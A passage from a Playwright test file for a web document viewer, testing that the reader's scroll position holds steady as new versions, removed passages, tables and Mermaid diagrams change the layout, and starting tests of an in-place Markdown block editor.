  // Waits for the frame to have the view as the page is scrolled now, under a bar covered tall, the moves of
  // the place taken.
  const viewTaken = (page: Page, f: Frame, covered = 0) =>
    expect.poll(async () => Math.abs((await f.evaluate(() => (globalThis as { viewTop?: number }).viewTop!)) + (await frameTop(page)) - covered)).toBeLessThan(1);

  // Runs the passages leaving, held, to their end, halfway through closing on the way, checking at each
  // stage that what moved measures stays put.
  async function leaveKeeping(page: Page, f: Frame, moved: () => Promise<number>): Promise<void> {
    const still = async () => {
      await expect.poll(moved).toBeLessThanOrEqual(2);
      await viewTaken(page, f);
      expect(await moved()).toBeLessThanOrEqual(2);
    };
    await still();
    await stepLeaving(f);
    for (const t of [250, 450]) {
      await f.evaluate((t) => document.querySelectorAll('.shit-removed').forEach((e) => e.getAnimations().forEach((a) => (a.currentTime = t))), t);
      await still();
    }
    await stepLeaving(f);
    await expect(removedPassages(page)).toHaveCount(0);
    await still();
  }

  for (const live of [true, false]) {
    test(`a version ${live ? 'arriving live' : 'replayed after a reconnect'} that changes the text at the top of the view leaves the first text after it that it kept where it was, the new text ending above it`, async ({ page }) => {
      await loadBundle(page, code);
      await show(page, body);
      const f = await frame(page);
      await holdAnimations(f);
      await readFrom(page, f, 'Paragraph 30:');
      const moved = await movedFromHere(page, f, 'Paragraph 31:');
      const newText = () =>
        f.evaluate(() => {
          const p = [...document.querySelectorAll('#doc > p')].find((p) => p.textContent!.startsWith('Paragraph 30, rewritten'))!;
          const { top, bottom } = p.getBoundingClientRect();
          return { top, bottom };
        });

      const longer = body.replace('Paragraph 30: ', `Paragraph 30, rewritten: ${'longer than it was '.repeat(30)}`);
      await arrives(page, body, longer, live);
      await expect.poll(moved).toBeLessThanOrEqual(2);
      const { top, bottom } = await newText();
      expect(bottom + (await frameTop(page))).toBeGreaterThan(10);
      expect(top + (await frameTop(page))).toBeLessThan(0);
      expect(await removedPassages(page).count()).toBe(0);
      await leaveKeeping(page, f, moved);
    });

    test(`a version ${live ? 'arriving live' : 'replayed after a reconnect'} that removes a passage across the view’s top leaves the text after it where it was`, async ({ page }) => {
      await loadBundle(page, code);
      await show(page, body);
      const f = await frame(page);
      await holdAnimations(f);
      await readFrom(page, f, 'Paragraph 30:');
      const moved = await movedFromHere(page, f, 'Paragraph 31:');

      await arrives(page, body, without(30), live);
      if (live) {
        // Drawn above the text after it, where it was.
        await expect(removedPassages(page)).toContainText('Paragraph 30:');
        await expect.poll(moved).toBeLessThanOrEqual(2);
        const bottom = await removedPassages(page).evaluate((e) => e.getBoundingClientRect().bottom);
        expect(bottom + (await frameTop(page))).toBeGreaterThan(10);
      } else expect(await removedPassages(page).count()).toBe(0);
      const above = await onScreen(page, f, 'Paragraph 29:');
      await leaveKeeping(page, f, moved);
      if (live) expect(await onScreen(page, f, 'Paragraph 29:')).toBeGreaterThan(above + 2);
    });
  }

  const longer = (doc: string, n: number, words: string) => doc.replace(`Paragraph ${n}: `, `Paragraph ${n}: ${`${words} `.repeat(30)}`);

  // A first version, which makes the paragraph at the view's top longer, the owner not scrolling since.
  async function firstVersion(page: Page, live: boolean): Promise<{ f: Frame; first: string }> {
    await loadBundle(page, code);
    await show(page, body);
    const f = await frame(page);
    await holdAnimations(f);
    await readFrom(page, f, 'Paragraph 30:');
    const moved = await movedFromHere(page, f, 'Paragraph 31:');
    const first = longer(body, 30, 'the first version');
    await arrives(page, body, first, live);
    await expect(page.frameLocator('iframe.doc-frame').locator('#doc')).toContainText('the first version');
    await expect.poll(moved).toBeLessThanOrEqual(2);
    await viewTaken(page, f);
    return { f, first };
  }

  for (const live of [true, false]) {
    test(`a second version ${live ? 'arriving live' : 'replayed after a reconnect'} before the owner scrolls that changes the text after the one the first changed at the top of the view leaves that one where it was`, async ({ page }) => {
      const { f, first } = await firstVersion(page, live);
      const moved = await movedFromHere(page, f, 'Paragraph 30:');

      await arrives(page, first, longer(first, 31, 'the second version'), live);
      await expect(page.frameLocator('iframe.doc-frame').locator('#doc')).toContainText('the second version');
      expect(await removedPassages(page).count()).toBe(0);
      await leaveKeeping(page, f, moved);
    });
  }

  test('a second live version before the owner scrolls that changes the text at the top of the view again leaves the text after it where it was', async ({ page }) => {
    const { f, first } = await firstVersion(page, true);
    const moved = await movedFromHere(page, f, 'Paragraph 31:');

    await arrives(page, first, longer(body, 30, 'the second version'));
    await expect(page.frameLocator('iframe.doc-frame').locator('#doc')).toContainText('the second version');
    expect(await removedPassages(page).count()).toBe(0);
    await leaveKeeping(page, f, moved);
  });

  test('a second live version while a passage the first removed across the view’s top closes leaves the text after it where it was', async ({ page }) => {
    await loadBundle(page, code);
    await show(page, body);
    const f = await frame(page);
    await holdAnimations(f);
    await readFrom(page, f, 'Paragraph 30:');
    const moved = await movedFromHere(page, f, 'Paragraph 31:');
    await arrives(page, body, without(30));
    await stepLeaving(f);
    await f.evaluate(() => document.querySelector('.shit-removed')!.getAnimations().forEach((a) => (a.currentTime = 400)));
    await viewTaken(page, f);
    await arrives(page, without(30), without(30, 60));
    await expect.poll(moved).toBeLessThanOrEqual(2);
  });

  test('a live version that rewrites several paragraphs from the view’s top leaves the first one after them where it was', async ({ page }) => {
    await loadBundle(page, code);
    await show(page, body);
    const f = await frame(page);
    await holdAnimations(f);
    await readFrom(page, f, 'Paragraph 30:');
    const moved = await movedFromHere(page, f, 'Paragraph 32:');

    await arrives(page, body, body.replace(paragraphs[29], 'Short.').replace(paragraphs[30], 'Short too.'));
    expect(await removedPassages(page).count()).toBe(0);
    await leaveKeeping(page, f, moved);
  });

  const table = `| Item | Value |\n|---|---|\n${Array.from({ length: 12 }, (_, i) => `| row ${i + 1} | ${i + 1} |`).join('\n')}`;
  const diagram = '```mermaid\ngraph TD\n  A-->B\n  B-->C\n  C-->D\n  D-->E\n```';

  for (const [what, block, box] of [['table', table, '.table-block'], ['diagram', diagram, '.mermaid-block']]) {
    for (const live of [true, false]) {
      test(`a version ${live ? 'arriving live' : 'replayed after a reconnect'} that adds lines above a ${what} across the view’s top leaves it, and the text after it, where they were`, async ({ page }) => {
        const older = body.replace('Paragraph 30:', `${block}\n\nParagraph 30:`);
        await loadBundle(page, code);
        await show(page, older);
        const f = await frame(page);
        const drawn = page.frameLocator('iframe.doc-frame').locator('.mermaid-diagram svg');
        if (what === 'diagram') await expect(drawn).toBeVisible();
        await readFrom(page, f, 'Paragraph 29:');
        const measure = () =>
          f.evaluate((s) => {
            const r = document.querySelector(s)!.getBoundingClientRect();
            return { top: r.top, height: r.height };
          }, box);
        // Deep in the box: further than a diagram's code, shown until it's drawn again, is tall.
        const { top, height } = await measure();
        await page.evaluate((y) => window.scrollBy(0, y), (await frameTop(page)) + top + height * 0.7);
        await viewTaken(page, f);
        const boxAt = async () => (await frameTop(page)) + (await measure()).top;
        const boxWas = await boxAt();
        expect(boxWas).toBeLessThan(0);
        const moved = await movedFromHere(page, f, 'Paragraph 30:');
        const boxMoved = async () => Math.abs((await boxAt()) - boxWas);

        await arrives(page, older, older.replace('Paragraph 3:', `Added: ${'a paragraph the agent added '.repeat(8)}\n\nParagraph 3:`), live);
        if (what === 'diagram') await expect(drawn).toBeVisible();
        await expect.poll(boxMoved).toBeLessThanOrEqual(2);
        await expect.poll(moved).toBeLessThanOrEqual(2);
        await viewTaken(page, f);
        expect(await boxMoved()).toBeLessThanOrEqual(2);
        expect(await moved()).toBeLessThanOrEqual(2);
      });
    }
  }

  const shortTable = table.split('\n').slice(0, 4).join('\n');
  const shortDiagram = '```mermaid\ngraph TD\n  A-->B\n```';

  for (const [what, block, short, box] of [['table', table, shortTable, '.table-block'], ['diagram', diagram, shortDiagram, '.mermaid-block']]) {
    test(`a ${what} that a version shortens to end above the view isn’t the place for the next one`, async ({ page }) => {
      const older = body.replace('Paragraph 30:', `${block}\n\nParagraph 30:`);
      const shorter = older.replace(block, short);
      await loadBundle(page, code);
      await show(page, older);
      const f = await frame(page);
      const drawn = page.frameLocator('iframe.doc-frame').locator('.mermaid-diagram svg');
      if (what === 'diagram') await expect(drawn).toBeVisible();
      await readFrom(page, f, 'Paragraph 29:');
      const rect = () =>
        f.evaluate((s) => {
          const r = document.querySelector(s)!.getBoundingClientRect();
          return { top: r.top, bottom: r.bottom, height: r.height };
        }, box);
      const { top, height } = await rect();
      await page.evaluate((y) => window.scrollBy(0, y), (await frameTop(page)) + top + height * 0.7);
      await viewTaken(page, f);

      await arrives(page, older, shorter, false);
      if (what === 'diagram') await expect(drawn).toBeVisible();
      expect((await frameTop(page)) + (await rect()).bottom).toBeLessThan(0);
      const moved = await movedFromHere(page, f, await atTop(page, f));

      await arrives(page, shorter, shorter.replace('Paragraph 30:', `Added: ${'a paragraph the agent added '.repeat(8)}\n\nParagraph 30:`), false);
      await expect.poll(moved).toBeLessThanOrEqual(2);
      await viewTaken(page, f);
      expect(await moved()).toBeLessThanOrEqual(2);
    });
  }

  test('a diagram in full screen is still the place for a version that arrives', async ({ page }) => {
    const older = body.replace('Paragraph 30:', `${diagram}\n\nParagraph 30:`);
    await loadBundle(page, code);
    await show(page, older);
    const f = await frame(page);
    const doc = page.frameLocator('iframe.doc-frame');
    await expect(doc.locator('.mermaid-diagram svg')).toBeVisible();
    await readFrom(page, f, 'Paragraph 29:');
    const top = await f.evaluate(() => document.querySelector('.mermaid-block')!.getBoundingClientRect().top);
    await page.evaluate((y) => window.scrollBy(0, y + 5), (await frameTop(page)) + top);
    await viewTaken(page, f);
    const moved = await movedFromHere(page, f, 'Paragraph 30:');

    await doc.getByRole('button', { name: 'Full screen', exact: true }).evaluate((e: HTMLElement) => e.click());
    await expect(page.locator('iframe.doc-frame')).toHaveClass(/fullscreen/);
    // Before the version arrives, the frame is the window's size and has laid out in it.
    await expect.poll(() => f.evaluate(() => innerHeight)).toBeLessThanOrEqual(page.viewportSize()!.height);
    await f.evaluate(() => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r))));
    await arrives(page, older, older.replace('Paragraph 3:', `Added: ${'a paragraph the agent added '.repeat(8)}\n\nParagraph 3:`));
    await expect(page.locator('iframe.doc-frame')).not.toHaveClass(/fullscreen/);
    await expect(doc.locator('.mermaid-diagram svg')).toBeVisible();
    await expect.poll(moved).toBeLessThanOrEqual(2);
    await viewTaken(page, f);
    expect(await moved()).toBeLessThanOrEqual(2);
  });

  for (const live of [true, false]) {
    test(`a diagram in the text a version ${live ? 'arriving live' : 'replayed after a reconnect'} changed at the top of the view, drawn late, leaves the text after it where it was`, async ({ page }) => {
      const mermaid = await holdMermaid(page);
      await loadBundle(page, code);
      await show(page, body);
      const f = await frame(page);
      await holdAnimations(f);
      await readFrom(page, f, 'Paragraph 30:');
      const moved = await movedFromHere(page, f, 'Paragraph 31:');

      await arrives(page, body, body.replace(paragraphs[29], `Rewritten: ${'a line or two '.repeat(20)}\n\n\`\`\`mermaid\ngraph TD\n  A-->B\n  B-->C\n  C-->D\n\`\`\``), live);
      expect(await removedPassages(page).count()).toBe(0);
      await leaveKeeping(page, f, moved);
      // A bar that comes over the window's top, as a notice does, isn't a scroll. Low, so the view's top is
      // still in the changed text.
      await page.evaluate(() => {
        const bar = document.createElement('div');
        bar.dataset.covers = 'top';
        bar.style.cssText = 'position: fixed; top: 0; height: 8px; width: 1px';
        document.body.append(bar);
      });
      await viewTaken(page, f, 8);

      const height = await frameHeight(page);
      mermaid.release();
      await expect(page.frameLocator('iframe.doc-frame').locator('.mermaid-diagram svg')).toBeVisible();
      await expect.poll(() => frameHeight(page)).toBeGreaterThan(height + 50);
      await expect.poll(moved).toBeLessThanOrEqual(2);
    });
  }

  test('a version that rewrites the text at the top of the view and a table after it, open full screen, leaves the text after them where it was', async ({ page }) => {
    // Wide enough to get its controls.
    const table = (cell: string) => `| N | ${cell} |\n| --- | --- |\n${Array.from({ length: 12 }, (_, i) => `| ${i + 1} | ${cell} ${'unbroken'.repeat(30)} |`).join('\n')}`;
    const older = body.replace('Paragraph 31:', `${table('old')}\n\nParagraph 31:`);
    const newer = older.replace(table('old'), table('new')).replace('Paragraph 30:', 'Paragraph 30, rewritten:');
    await loadBundle(page, code);
    await show(page, older);
    const f = await frame(page);
    // Narrower than the window, as beside the threads, so full screen wraps the text anew.
    await page.locator('.doc-frame-slot').evaluate((e) => (e.style.width = '60%'));
    await frame(page);
    await readFrom(page, f, 'Paragraph 30:');
    const moved = await movedFromHere(page, f, 'Paragraph 31:');

    // Without the pointer, whose click scrolls the controls into view.
    await page.frameLocator('iframe.doc-frame').getByRole('button', { name: 'Full screen', exact: true }).evaluate((e: HTMLElement) => e.click());
    await expect(page.locator('iframe.doc-frame')).toHaveClass(/fullscreen/);
    await expect.poll(() => f.evaluate(() => innerWidth)).toBe(page.viewportSize()!.width);

    await page.evaluate((s) => window.docFrame.version(s), newer);
    await expect(page.locator('iframe.doc-frame')).not.toHaveClass(/fullscreen/);
    await expect(page.frameLocator('iframe.doc-frame').locator('td').nth(1)).toContainText('new');
    await expect.poll(moved).toBeLessThanOrEqual(2);
    await viewTaken(page, f);
    expect(await moved()).toBeLessThanOrEqual(2);
    // The width kept for the measure is given back.
    expect(await f.evaluate(() => document.documentElement.style.width)).toBe('');
  });

  test('a live version that removes the doc’s last paragraph at the top of the view draws the end of the one before it there, and the removed one under it', async ({ page }) => {
    const last = `The last: ${'more than fills the window '.repeat(400)}`;
    const older = `${body}\n${last}\n`;
    await loadBundle(page, code);
    await show(page, older);
    const f = await frame(page);
    await holdAnimations(f);
    await readFrom(page, f, 'The last:');
    const top = await onScreen(page, f, 'The last:');

    await arrives(page, older, body);
    await expect(removedPassages(page)).toContainText('The last:');
    const lastLine = async () => (await frameTop(page)) + (await f.evaluate(() => document.querySelector('.shit-removed')!.previousElementSibling!.getBoundingClientRect().bottom)) - top;
    await expect.poll(lastLine).toBeGreaterThan(0);
    await expect.poll(lastLine).toBeLessThan(40);
    const under = await f.evaluate(() => document.querySelector('.shit-removed')!.previousElementSibling!.textContent!.slice(0, 13));
    expect(under).toBe('Paragraph 60:');
  });

  test('a passage a live version removed that the whole view is in shows, though blank lines are left where it was', async ({ page }) => {
    const long = `Long: ${'more than fills the window '.repeat(400)}`;
    const older = body.replace('Paragraph 30:', `${long}\n\nParagraph 30:`);
    await loadBundle(page, code);
    await show(page, older);
    const f = await frame(page);
    await holdAnimations(f);
    await readFrom(page, f, 'Long:');

    const newer = older.replace(long, '');
    const [removal] = liveChanges(older, newer).removals;
    await page.evaluate(([s, c]) => window.docFrame.version(s, [], [c]), [newer, { id: 'change-0', start: removal.at, end: removal.at, removed: removal.text }] as const);
    await expect(removedPassages(page)).toContainText('Long:');
  });

  test('in the source view, whose lines are drawn anew with the passage removed, a live version that removes one across the view’s top leaves the line after it where it was', async ({ page }) => {
    await loadBundle(page, code);
    await show(page, body, [], [], 'source');
    const f = await frame(page);
    await holdAnimations(f);
    await readFrom(page, f, 'Paragraph 30:');
    const moved = await movedFromHere(page, f, 'Paragraph 31:');

    const at = without(30).indexOf('Paragraph 31:');
    const removed = { id: 'change-1', start: at, end: at, removed: `${paragraphs[29]}\n\n` };
    await page.evaluate(([s, c]) => window.docFrame.version(s, [], [c]), [without(30), removed] as const);
    await expect(removedPassages(page)).toContainText('Paragraph 30:');
    await leaveKeeping(page, f, moved);
  });

  test('a passage leaving that the owner scrolled within closes without moving the text after it', async ({ page }) => {
    await loadBundle(page, code);
    await show(page, body);
    const f = await frame(page);
    await holdAnimations(f);
    await readFrom(page, f, 'Paragraph 30:');
    await arrives(page, body, without(30));
    await expect(removedPassages(page)).toBeVisible();
    await viewTaken(page, f);

    await page.evaluate(() => window.scrollBy(0, 10));
    await viewTaken(page, f);
    await leaveKeeping(page, f, await movedFromHere(page, f, 'Paragraph 31:'));
  });

  test('a passage a live version removed at the doc’s start, where the page can’t scroll as far up as it is tall, shows without moving the text after it', async ({ page }) => {
    await loadBundle(page, code);
    await show(page, body);
    const f = await frame(page);
    await holdAnimations(f);
    await readFrom(page, f, 'Paragraph 1:');
    expect(await scrollY(page)).toBeGreaterThan(0);
    const moved = await movedFromHere(page, f, 'Paragraph 2:');

    await arrives(page, body, without(1));
    await expect(removedPassages(page)).toBeVisible();
    await viewTaken(page, f);
    expect(await moved()).toBeLessThanOrEqual(2);
  });

  test('a passage a live version removed in the view shows and closes, the view’s first line staying put', async ({ page }) => {
    await loadBundle(page, code);
    await show(page, body);
    const f = await frame(page);
    await holdAnimations(f);
    await readFrom(page, f, 'Paragraph 30:');
    const line = await onScreen(page, f, 'Paragraph 30:');
    const kept = async () => Math.abs((await onScreen(page, f, 'Paragraph 30:')) - line);

    await arrives(page, body, without(31));
    await expect(removedPassages(page)).toBeVisible();
    await expect(removedPassages(page)).toContainText('Paragraph 31:');
    await expect.poll(kept).toBeLessThanOrEqual(2);
    await stepLeaving(f);
    await expect.poll(kept).toBeLessThanOrEqual(2);
    await stepLeaving(f);
    await expect(removedPassages(page)).toHaveCount(0);
    await expect.poll(kept).toBeLessThanOrEqual(2);
  });

  test('a passage leaving that the owner scrolled past closes without moving the view’s first line', async ({ page }) => {
    await loadBundle(page, code);
    await show(page, body);
    const f = await frame(page);
    await holdAnimations(f);
    await readFrom(page, f, 'Paragraph 30:');
    await arrives(page, body, without(31));
    await expect(removedPassages(page)).toBeVisible();

    await readFrom(page, f, 'Paragraph 40:');
    const before = { line: await onScreen(page, f, 'Paragraph 40:'), scrolled: await scrollY(page) };
    const kept = async () => Math.abs((await onScreen(page, f, 'Paragraph 40:')) - before.line);
    await stepLeaving(f);
    await f.evaluate(() => document.querySelectorAll('.shit-removed').forEach((e) => e.getAnimations().forEach((a) => (a.currentTime = 250))));
    await expect.poll(kept).toBeLessThanOrEqual(2);
    await stepLeaving(f);
    await expect(removedPassages(page)).toHaveCount(0);
    await expect.poll(kept).toBeLessThanOrEqual(2);
    expect(await scrollY(page)).toBeLessThan(before.scrolled - 2);
  });

  test('a version too short for the window to scroll as far as the place needs scrolls as far as it can', async ({ page }) => {
    await loadBundle(page, code);
    await show(page, body);
    const f = await frame(page);
    await readFrom(page, f, 'Paragraph 50:');
    const line = await onScreen(page, f, 'Paragraph 50:');

    await f.evaluate(() => ((globalThis as { viewTop?: number }).viewTop = NaN));
    await arrives(page, body, without(...Array.from({ length: 10 }, (_, i) => 40 + i), ...Array.from({ length: 10 }, (_, i) => 51 + i)), false);
    // Once the frame has the view the page scrolled to.
    await expect.poll(async () => (await f.evaluate(() => (globalThis as { viewTop?: number }).viewTop)) === -(await frameTop(page))).toBe(true);
    expect(await onScreen(page, f, 'Paragraph 50:')).toBeGreaterThan(line + 2);
    const scrolled = await scrollY(page);
    expect(scrolled).toBeGreaterThan(0);
    // As far as it can: no further.
    await page.evaluate(() => window.scrollBy(0, 1e6));
    expect(await scrollY(page)).toBeLessThanOrEqual(scrolled + 1);
  });

  test('a text size the owner chooses moves the doc as before, and the place is read again from there', async ({ page }) => {
    const mermaid = await holdMermaid(page);
    await loadBundle(page, code);
    await show(page, withDiagram);
    const f = await frame(page);
    await readFrom(page, f, 'Paragraph 30:');
    const before = { scrolled: await scrollY(page), height: await frameHeight(page) };

    await page.evaluate(() => window.docFrame.textSize('largest'));
    await expect.poll(() => frameHeight(page)).toBeGreaterThan(before.height);
    await frame(page);
    expect(await scrollY(page)).toBe(before.scrolled);
    const top = await atTop(page, f);
    expect(top).not.toBe('Paragraph 30: ');
    const line = await onScreen(page, f, top);

    const height = await frameHeight(page);
    mermaid.release();
    await firstDrawn(page);
    await expect.poll(() => frameHeight(page)).not.toBe(height);
    await expect.poll(async () => Math.abs((await onScreen(page, f, top)) - line)).toBeLessThanOrEqual(2);
  });

  test('a view the owner chooses moves the doc as before, and the place is read again from there', async ({ page }) => {
    const mermaid = await holdMermaid(page);
    await loadBundle(page, code);
    await show(page, withDiagram, [], [], 'source');
    const f = await frame(page);
    await readFrom(page, f, 'Paragraph 30:');
    const before = { line: await onScreen(page, f, 'Paragraph 30:'), scrolled: await scrollY(page) };

    await page.evaluate(() => window.docFrame.view('rendered'));
    await expect(page.frameLocator('iframe.doc-frame').locator('.source-line')).toHaveCount(0);
    await frame(page);
    // The rendered view's fonts, loading once it's read, move the place it read by a pixel, which is kept.
    expect(Math.abs((await scrollY(page)) - before.scrolled)).toBeLessThanOrEqual(2);
    expect(Math.abs((await onScreen(page, f, 'Paragraph 30:')) - before.line)).toBeGreaterThan(2);
    const top = await atTop(page, f);
    const line = await onScreen(page, f, top);

    // On a desktop, the rendered doc ends a little below the view, so the diagram's last move, up as it's
    // fitted, comes with a shorter doc.
    const height = await frameHeight(page);
    mermaid.release();
    await expect(page.frameLocator('iframe.doc-frame').locator('.mermaid-diagram svg')).toBeVisible();
    await expect.poll(() => frameHeight(page)).not.toBe(height);
    await expect.poll(async () => Math.abs((await onScreen(page, f, top)) - line)).toBeLessThanOrEqual(2);
  });

  test('Show changes the owner turns on moves the doc as before, and the place is read again from there', async ({ page }) => {
    const mermaid = await holdMermaid(page);
    await loadBundle(page, code);
    await show(page, withDiagram);
    const f = await frame(page);
    await readFrom(page, f, 'Paragraph 30:');
    const before = { line: await onScreen(page, f, 'Paragraph 30:'), scrolled: await scrollY(page) };

    const at = withDiagram.indexOf('Paragraph 2:');
    const changes = [{ id: 'change-1', start: at, end: at, removed: `Gone: ${'a passage the agent removed, a few lines long '.repeat(4)}\n\n` }];
    await show(page, withDiagram, [], changes);
    await expect(page.frameLocator('iframe.doc-frame').locator('.shit-removed')).toBeVisible();
    await frame(page);
    expect(await scrollY(page)).toBe(before.scrolled);
    expect(await onScreen(page, f, 'Paragraph 30:')).toBeGreaterThan(before.line + 2);
    const top = await atTop(page, f);
    const line = await onScreen(page, f, top);

    const height = await frameHeight(page);
    mermaid.release();
    await firstDrawn(page);
    await expect.poll(() => frameHeight(page)).not.toBe(height);
    await expect.poll(async () => Math.abs((await onScreen(page, f, top)) - line)).toBeLessThanOrEqual(2);
  });

  test('a view the page sent before it took a move of the place is read as moved by it', async ({ page }) => {
    type Dropping = { dropping?: boolean; dropped: number };
    // Ahead of the viewer's listener, which a later one, capturing or not, runs after.
    await page.addInitScript(() => {
      const w = window as unknown as Dropping;
      w.dropped = 0;
      addEventListener('message', (e) => {
        if (!w.dropping || e.data?.kind !== 'place') return;
        w.dropped++;
        e.stopImmediatePropagation();
      });
    });
    const mermaid = await holdMermaid(page);
    await loadBundle(page, code);
    await show(page, withDiagram);
    const f = await frame(page);
    await readFrom(page, f, 'Paragraph 30:');
    const scrolled = await scrollY(page);
    // The page never takes the moves, so each view it sends is one from before them.
    await page.evaluate(() => ((window as unknown as Dropping).dropping = true));

    mermaid.release();
    await firstDrawn(page);
    await expect.poll(() => page.evaluate(() => (window as unknown as Dropping).dropped)).toBeGreaterThan(0);
    expect(await scrollY(page)).toBe(scrolled);
    const range = (n: number) => {
      const start = withDiagram.indexOf(`Paragraph ${n}:`);
      return { start, end: start + paragraphs[n - 1].length };
    };
    await page.evaluate((ranges) => window.docFrame.sides(ranges, []), [range(29), range(30)]);
    await expect.poll(async () => (await reported(page)).sides).toMatchObject([{ ranges: ['above', 'in'], points: [] }]);
  });

  test('the viewer can ask where source ranges and points are from the view, and their boxes', async ({ page }) => {
    await loadBundle(page, code);
    await show(page, body);
    const f = await frame(page);
    await readFrom(page, f, 'Paragraph 30:');
    const range = (n: number) => {
      const start = body.indexOf(`Paragraph ${n}:`);
      return { start, end: start + paragraphs[n - 1].length };
    };
    const ask = { ranges: [range(1), range(30), range(60)], points: [range(2).start, range(31).start, range(59).start] };
    await page.evaluate(({ ranges, points }) => window.docFrame.sides(ranges, points), ask);
    await expect.poll(async () => (await reported(page)).sides).toMatchObject([{ ranges: ['above', 'in', 'below'], points: ['above', 'in', 'below'] }]);
    // Where each is drawn in the frame: Paragraph 30 where the page reads it.
    const [{ boxes }] = (await reported(page)).sides;
    const [p1, p30, p60] = await Promise.all([1, 30, 60].map((n) => f.locator('p', { hasText: `Paragraph ${n}:` }).first().boundingBox()));
    const frameTop = (await page.locator('iframe.doc-frame').boundingBox())!.y;
    // The text's lines, within its paragraph's box.
    for (const [box, p] of [boxes[0], boxes[1], boxes[2]].map((b, i) => [b, [p1, p30, p60][i]] as const)) {
      expect(box!.top).toBeGreaterThanOrEqual(p!.y - frameTop - 1);
      expect(box!.top + box!.height).toBeLessThanOrEqual(p!.y - frameTop + p!.height + 1);
      expect(box!.height).toBeGreaterThan(0);
    }
    expect(boxes.slice(3).every((b) => b !== null)).toBe(true);
  });
});

// The text field a block turns into for the owner to edit it, driven by
// the page's editor as the review's page drives it.
const editor = (page: Page) => page.frameLocator('iframe.doc-frame').locator('.doc-editor');
const topOf = (l: Locator) => l.evaluate((e) => e.getBoundingClientRect().top);

// bar: the page's bar holds the field's Cancel and Save, as a phone's does. It covers the window's last row,
// where frame() checks the frame gets the pointer, so it shows after.
async function editable(page: Page, source: string, bar = false) {
  await loadBundle(page, code);
  const doc = await show(page, source);
  await page.evaluate(() => window.docFrame.edits(true));
  const f = await frame(page);
  if (bar) await page.evaluate(() => window.docFrame.edits(true, true));
  return { doc, f };
}

// Waits until the frame took the view the page has now, and the page what the frame asked of it then: the
// frame answers for sides after it.
async function settled(page: Page) {
  const frames = () => page.evaluate(() => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r))));
  await frames();
  const asked = (await reported(page)).sides.length;
  await page.evaluate(() => window.docFrame.sides([], [0]));
  await expect.poll(async () => (await reported(page)).sides.length).toBe(asked + 1);
  await frames();
}

test.describe('the field a block is edited in', () => {
  test.skip(({ isMobile }) => isMobile, 'a phone’s is the field opened by its tap, below');

  const SOURCE = '# Relay\n\nThe relay forwards frames between instances and browsers.\n\n## Instances\n\n- one\n- two\n  - nested\n\nEach instance registers with its id.\n';
  const PARAGRAPH = 'The relay forwards frames between instances and browsers.';

  // Opens the block holding the first character of text, as the pencil or E will.
  async function open(page: Page, source: string, text: string) {
    await page.evaluate((offset) => window.docFrame.open(offset), source.indexOf(text));
    await expect(fieldText(page)).toBeFocused();
  }

  test('the field takes the focus the viewer gives back only if the focus left the frame from it', async ({ page }) => {
    const { doc } = await editable(page, SOURCE);
    await open(page, SOURCE, PARAGRAPH);
    await page.evaluate(() => document.body.append(document.createElement('button')));
    const leaveAndReturn = async () => {
      await page.locator('body > button').focus();
      await page.locator('iframe.doc-frame').evaluate((f) => (f.focus(), f.dispatchEvent(new Event('shit:focus-back'))));
      await settled(page);
    };
    await leaveAndReturn();
    await expect(fieldText(page)).toBeFocused();

    // Out of the field within the frame. The drag and the right press leave it before any mouseup.
    const heading = doc.locator('h1');
    const away: [string, () => Promise<unknown>][] = [
      ['click', () => heading.click()],
      ['Tab', () => page.keyboard.press('Tab')],
      ['drag', async () => {
        await heading.evaluate((e) => ((e as HTMLElement).draggable = true));
        await heading.hover();
        await page.mouse.down();
        await doc.locator('h2').hover();
      }],
      ['right press', async () => {
        await heading.hover();
        await page.mouse.down({ button: 'right' });
      }],
    ];
    for (const [how, leave] of away) {
      await fieldText(page).click();
      await expect(fieldText(page), how).toBeFocused();
      await leave();
      await expect(fieldText(page), how).not.toBeFocused();
      await leaveAndReturn();
      await expect(fieldText(page), how).not.toBeFocused();
      await page.mouse.up();
      await page.mouse.up({ button: 'right' });
    }
  });

  test('a block opens in place as a mono field holding its source, the strip under it naming it, with Cancel and Save, and closes back to the block', async ({ page }) => {
    const { doc } = await editable(page, SOURCE);
    const heading = doc.locator('h1');
    const paragraph = doc.locator('p', { hasText: 'forwards frames' });
    const before = { heading: await topOf(heading), paragraph: await topOf(paragraph) };

    await open(page, SOURCE, PARAGRAPH);
    await expectField(doc.getByRole('textbox', { name: 'Paragraph, Markdown source' }), PARAGRAPH);
    await expect(paragraph).toBeHidden();
    expect(await fieldText(page).evaluate((e) => getComputedStyle(e).fontFamily)).toContain('JetBrains Mono');
    await expect(editor(page).locator('.doc-editor-kind')).toHaveText('Paragraph · Markdown');
    await expect(editor(page).getByRole('button')).toHaveText(['Preview', 'Cancel', 'SaveCtrl+↵']);
    // Below the field.
    const strip = await editor(page).locator('.doc-editor-strip').boundingBox();
    expect(strip!.y).toBeGreaterThan((await fieldText(page).boundingBox())!.y);
    // What the owner reads stays put: the block's top, and the doc above it.
    expect(Math.abs((await topOf(editor(page))) - before.paragraph)).toBeLessThanOrEqual(1);
    expect(await topOf(heading)).toBe(before.heading);

    await editor(page).getByRole('button', { name: 'Cancel' }).click();
    await expect(editor(page)).toHaveCount(0);
    await expect(paragraph).toBeVisible();
    expect(await topOf(paragraph)).toBe(before.paragraph);
    expect((await reported(page)).fieldActions).toEqual(['cancel']);

    // A heading's top too, whose margin is a paragraph's and more.
    const subheading = doc.locator('h2');
    const at = await topOf(subheading);
    await open(page, SOURCE, '## Instances');
    await expectField(doc.getByRole('textbox', { name: 'Heading, Markdown source' }), '## Instances');
    expect(Math.abs((await topOf(editor(page))) - at)).toBeLessThanOrEqual(1);
    await page.keyboard.press('Escape');
    await expect(editor(page)).toHaveCount(0);

    // A list item opens alone, in its list, with its indentation.
    const nested = doc.locator('li li');
    await open(page, SOURCE, '  - nested');
    await expectField(doc.getByRole('textbox', { name: 'List item, Markdown source' }), '  - nested');
    await expect(nested).toBeHidden();
    await expect(doc.locator('li', { hasText: 'one' }).first()).toBeVisible();
    expect(await editor(page).evaluate((e) => e.closest('ul') !== null)).toBe(true);

    // The doc taking no more edits closes it.
    await page.evaluate(() => window.docFrame.edits(false));
    await expect(editor(page)).toHaveCount(0);
    await expect(nested).toBeVisible();
  });

  test('what the owner types reaches the page a moment after they stop, the field growing below its top, and the strip shows saving and a refusal', async ({ page }) => {
    const { doc } = await editable(page, SOURCE);
    const heading = doc.locator('h1');
    await open(page, SOURCE, PARAGRAPH);
